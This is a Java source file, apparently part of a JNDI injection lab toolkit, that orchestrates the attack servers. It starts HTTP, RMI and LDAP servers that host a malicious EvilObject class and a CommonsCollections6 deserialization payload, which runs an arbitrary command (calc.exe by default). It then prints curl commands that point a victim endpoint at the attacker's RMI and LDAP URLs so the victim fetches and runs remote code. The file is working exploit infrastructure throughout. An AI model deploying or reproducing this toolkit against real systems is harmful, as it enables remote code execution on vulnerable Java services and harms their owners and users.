package com.jndilab.attack;

/**
 * Main orchestrator for the JNDI attack toolkit.
 *
 * Starts three servers:
 *   1. HTTP  — hosts EvilObject.class for remote class loading
 *   2. RMI   — returns References pointing to the HTTP server
 *   3. LDAP  — returns References (class loading + deserialization)
 *
 * Usage:
 *   java -jar attack-server.jar [http-port] [rmi-port] [ldap-port] [command]
 *
 * Defaults: HTTP=8088, RMI=1099, LDAP=1389, command=calc.exe
 */
public class AttackServerMain {

    public static void main(String[] args) throws Exception {
        int httpPort = args.length > 0 ? Integer.parseInt(args[0]) : 8088;
        int rmiPort  = args.length > 1 ? Integer.parseInt(args[1]) : 1099;
        int ldapPort = args.length > 2 ? Integer.parseInt(args[2]) : 1389;
        String command = args.length > 3 ? args[3] : "calc.exe";

        // Determine the attacker IP
        String localIp = java.net.InetAddress.getLocalHost().getHostAddress();
        String httpUrl = "http://" + localIp + ":" + httpPort + "/";

        System.out.println("==================================================");
        System.out.println("  JNDI Attack Toolkit");
        System.out.println("==================================================");
        System.out.println("  Attacker IP : " + localIp);
        System.out.println("  HTTP  port  : " + httpPort + "  (payload hosting)");
        System.out.println("  RMI   port  : " + rmiPort + "  (Reference server)");
        System.out.println("  LDAP  port  : " + ldapPort + "  (Reference + Ser)");
        System.out.println("  Command     : " + command);
        System.out.println("==================================================");

        // 1. Generate the CommonsCollections serialized payload for LDAP
        LdapServer ldapServer = new LdapServer(ldapPort, httpUrl);
        try {
            System.out.println("\n[*] Generating CommonsCollections6 payload...");
            byte[] payload = GadgetGenerator.generate(command);
            ldapServer.setSerializedPayload(payload);
            System.out.println("[+] Payload generated: " + payload.length + " bytes");
        } catch (Exception e) {
            System.err.println("[!] CC6 payload generation failed (missing dependencies?): "
                    + e.getMessage());
            System.err.println("[!] LDAP will still work for remote class loading mode.");
        }

        // 2. Find and determine the EvilObject.class file path
        //    (it will be in target/classes after mvn compile)
        String classFilePath = "attack-server/target/classes/com/jndilab/attack/EvilObject.class";
        // Also try without the module prefix
        java.nio.file.Path altPath = java.nio.file.Paths.get(
                "target/classes/com/jndilab/attack/EvilObject.class");
        if (java.nio.file.Files.exists(altPath)) {
            classFilePath = altPath.toString();
        }

        // 3. Start all servers
        HttpServer httpServer = new HttpServer(httpPort, classFilePath);
        RmiServer rmiServer = new RmiServer(rmiPort, httpUrl);

        httpServer.start();
        rmiServer.start();
        ldapServer.start();

        System.out.println("\n==================================================");
        System.out.println("  All servers are running. Attack URLs:");
        System.out.println("--------------------------------------------------");
        System.out.println("  RMI : rmi://" + localIp + ":" + rmiPort + "/evil");
        System.out.println("  LDAP: ldap://" + localIp + ":" + ldapPort +
                "/dc=attacker,dc=com");
        System.out.println("--------------------------------------------------");
        System.out.println("  RMI attack (remote class loading):");
        System.out.println("    curl 'http://victim:8080/api/users/direct?" +
                "url=rmi://" + localIp + ":" + rmiPort + "/evil'");
        System.out.println();
        System.out.println("  LDAP attack (deserialization bypass):");
        System.out.println("    curl 'http://victim:8080/api/users/direct?" +
                "url=ldap://" + localIp + ":" + ldapPort +
                "/dc=attacker,dc=com'");
        System.out.println();
        System.out.println("  LDAP attack (remote class loading, needs");
        System.out.println("  -Dcom.sun.jndi.ldap.object.trustURLCodebase=true):");
        System.out.println("    curl 'http://victim:8080/api/users/direct?" +
                "url=ldap://" + localIp + ":" + ldapPort +
                "/dc=attacker,dc=com'");
        System.out.println("==================================================");

        // Keep alive
        Runtime.getRuntime().addShutdownHook(new Thread(() -> {
            System.out.println("\n[*] Shutting down...");
            httpServer.stop();
            ldapServer.stop();
        }));

        System.out.println("\n[*] Press Ctrl+C to stop all servers.");
        Thread.currentThread().join();
    }
}
